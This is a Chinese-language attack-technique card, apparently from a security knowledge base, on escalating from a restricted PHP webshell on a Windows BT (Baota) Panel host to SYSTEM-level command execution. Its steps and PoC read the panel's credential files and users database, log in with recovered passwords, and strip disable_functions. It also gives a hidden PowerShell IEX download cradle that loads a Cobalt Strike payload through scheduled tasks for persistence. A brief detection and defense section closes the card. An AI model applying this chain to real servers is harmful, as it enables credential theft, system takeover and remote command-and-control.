---
id: web-php-bt-panel-windows-btsoft-credential-disabled-function-unlock
title: Windows 宝塔面板 BtSoft 配置取证：读 admin_path/port/default.pl/default.db 登录面板，删除禁用函数恢复命令执行
type: scenario
domain: web
path: web/php
technique: bt-panel-windows-btsoft-credentials-disable-functions-unlock
tags:
- baota
- bt-panel
- windows
- btsoft
- disable-functions
- webshell
- post-exploitation
- credential
- scheduled-task
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-17'
verification:
  verified_by: verifier-V881
  verified_at: '2026-11-17T00:51:34+08:00'
  notes: 已对照原文与 25-33 图核对 admin_path /e1VOsmtO、port.pl 8888、default.pl jSKyFFdj、default.db users 表、登录面板、软件管理→PHP-5.3→删除 system 后 whoami 为 nt authority\system、计划任务 PowerShell 载荷；面板路径以截图 C:/BtSoft/panel/data 为准（原文正文有 panel/panel 笔误），并删除了原文未提及的 domain.conf/hhtps.pl 一行。PoC 未实跑。
url: /docs/web/php/web-php-bt-panel-windows-btsoft-credential-disabled-function-unlock/
draft: false
kb_aliases:
- Windows 宝塔面板提权
- BtSoft 面板凭据
- C:/BtSoft/panel/data
- 宝塔禁用函数解除
- disable_functions bypass 宝塔
- 宝塔计划任务执行
---

## 一句话结论

在 Windows 主机上拿到 PHP webshell 但 `system`/`exec` 等函数被 `disable_functions` 禁用时，可读取宝塔 Windows 面板（BtSoft）的 `C:/BtSoft/panel/data/admin_path.pl`、`port.pl`、`default.pl`、`default.db` 拿到面板入口、端口、初始密码或 users 表账号，登录面板后在「软件管理 → PHP → 禁用函数」中删除 `system` 等条目，即可让原 webshell 恢复命令执行（本例进程权限为 `nt authority\system`）；面板的计划任务同样可用来以 SYSTEM 权限执行 PowerShell 等载荷。

## 原理

- **宝塔面板以高权限运行**：Windows 宝塔面板服务通常以 SYSTEM 运行，其数据目录 `C:/BtSoft/panel/data` 记录面板自身的访问入口与账号；PHP 站点的 webshell 若与面板同机且文件 ACL 过宽，可直接读取这些文件。
- **关键文件**：
  - `data/admin_path.pl`：面板安全入口路径（如 `/e1VOsmtO`），登录 URL 必须是 `http://host:8888/<admin_path>/`；
  - `data/port.pl`：面板监听端口（默认 8888）；
  - `data/default.pl`：面板初始/默认密码（部分安装版本保留，本例为 `jSKyFFdj`）；
  - `panel/data/default.db`：SQLite 数据库，`users` 表保存面板账号、密码哈希与 salt；
- **禁用函数由面板管理**：宝塔把 PHP 的 `disable_functions` 集中管理在「软件管理 → PHP 版本 → 禁用函数」中，面板有权限改写对应 `php.ini`；登录面板后删除 `system`（以及 `exec`、`shell_exec`、`passthru` 等）并保存，PHP-FPM/Apache 重新加载配置后，webshell 中的 `system()` 即可执行。
- **为什么能拿 SYSTEM**：Web 服务（Apache/PHP）在 Windows 宝塔上常以高权限服务账户或 SYSTEM 运行；解除函数限制后，webshell 直接继承该进程权限，本例 `whoami` 返回 `nt authority\system`。
- **计划任务通道**：面板「计划任务」可以创建 Shell/PowerShell 脚本任务，按周期以面板服务权限执行；即使不解除函数，也可用它下载并运行 Cobalt Strike 的 PowerShell 载荷（`powershell -nop -w hidden -c "IEX ((new-object net.webclient).downloadstring('http://.../payload.ps1'))"`）。

## 触发条件

- 目标为 Windows + 宝塔面板（BtSoft），面板 8888 端口可从攻击者/webshell 所在网络访问。
- 已获得同机 PHP webshell，且 `disable_functions` 拦截命令执行，但 Web 进程对该面板数据目录可读。
- 面板使用初始/默认密码或 users 表可读并可离线破解；未启用二次验证或 IP 白名单限制。
- 若仅能读取文件、无法登录面板，则需要 `default.db` 中账号哈希可破解或其他入口。

## 利用步骤

1. 在 webshell 中读取面板数据文件：
   `C:/BtSoft/panel/data/admin_path.pl`、`port.pl`、`default.pl`，并尝试下载 `C:/BtSoft/panel/data/default.db`。
2. 若 `default.pl` 有初始密码则直接使用；否则用 SQLite 打开 `default.db` 的 `users` 表，按 `username/password/salt` 格式离线破解或复用已有口令。
3. 拼接登录地址 `http://<host>:<port>/<admin_path>/` 登录面板。
4. 进入「软件管理 → PHP 版本（如 PHP-5.3）→ 禁用函数」，在列表中找到 `system`（以及 `exec`、`shell_exec`、`passthru` 等）并删除，点保存确认。
5. 回到 webshell 执行 `whoami`/`system('whoami')` 验证命令执行恢复；示例返回 `nt authority\system`。
6. 需要持久化/上线 C2 时，在面板「计划任务」新建任务，脚本内容为 PowerShell 远程加载（`IEX ((new-object net.webclient).downloadstring('http://.../payload.ps1'))`），设置执行周期并运行。
7. 记录读取的文件路径、面板入口、修改的禁用函数与执行结果作为证据。

## PoC

```text
# 1) webshell 中读取宝塔面板配置（Windows 路径）
C:/BtSoft/panel/data/admin_path.pl   ->  /e1VOsmtO
C:/BtSoft/panel/data/port.pl         ->  8888
C:/BtSoft/panel/data/default.pl      ->  jSKyFFdj
C:/BtSoft/panel/data/default.db      ->  SQLite users 表

# 2) 查询 default.db 的账号
sqlite3 default.db "select username,password,salt from users;"

# 3) 登录面板
http://<host>:8888/<admin_path>/

# 4) 软件管理 -> PHP -> 禁用函数 -> 删除 system -> 保存

# 5) 验证
system('whoami');   # nt authority\system
```

## 变体与关联

- 变体：Linux 宝塔的同类文件在 `/www/server/panel/data/`（`port.pl`/`admin_path.pl`/`default.db`），已有 [[web-php-bt-panel-default-db-user-table-admin-takeover]]（离线改 default.db）与 [[web-php-bt-panel-default-credential-scheduled-task-reverse-shell]]（默认口令 + 计划任务反弹）两张卡；本卡针对 Windows BtSoft 路径与「面板解除 disable_functions」这一恢复命令执行的路径。
- 变体：面板未暴露或入口未知时，仍可通过 `php.ini` 可写、Apache 配置可写等方式解除限制；宝塔计划任务也可用于下载执行任意 exe/ps1。
- 关联：[[web-php-bt-panel-phpmyadmin-unauth-direct-login]]（宝塔 phpMyAdmin 未授权入口）、[[web-php-open-basedir-bypass-user-ini-override]]（PHP 层绕过 open_basedir/函数限制的另一路线）。
- 边界：面板数据目录不可读、面板口令强随机且 users 哈希不可破、启用了面板二次验证/IP 白名单时链断；删除禁用函数会影响全站 PHP，操作前需确认影响范围。

## 检测与防御

- 检测：Web 访问日志出现对 `C:/BtSoft/panel/data` 的读取异常、webshell 进程访问面板数据文件；宝塔日志中出现 `禁用函数` 修改（`system` 等被删除）、计划任务新增 PowerShell/下载类脚本。
- 防御：面板仅绑定内网/回环并限制来源 IP；修改默认密码并启用强口令与二次验证；收紧 `C:/BtSoft/panel/data` 的 ACL，禁止 Web 进程读取；生产环境禁用不必要的危险 PHP 函数，并在主机层用 AppLocker/最小权限账户限制 Web 进程权限。
- 运营：定期审计面板 users 表与计划任务；监控 `php.ini` 的 `disable_functions` 变更。
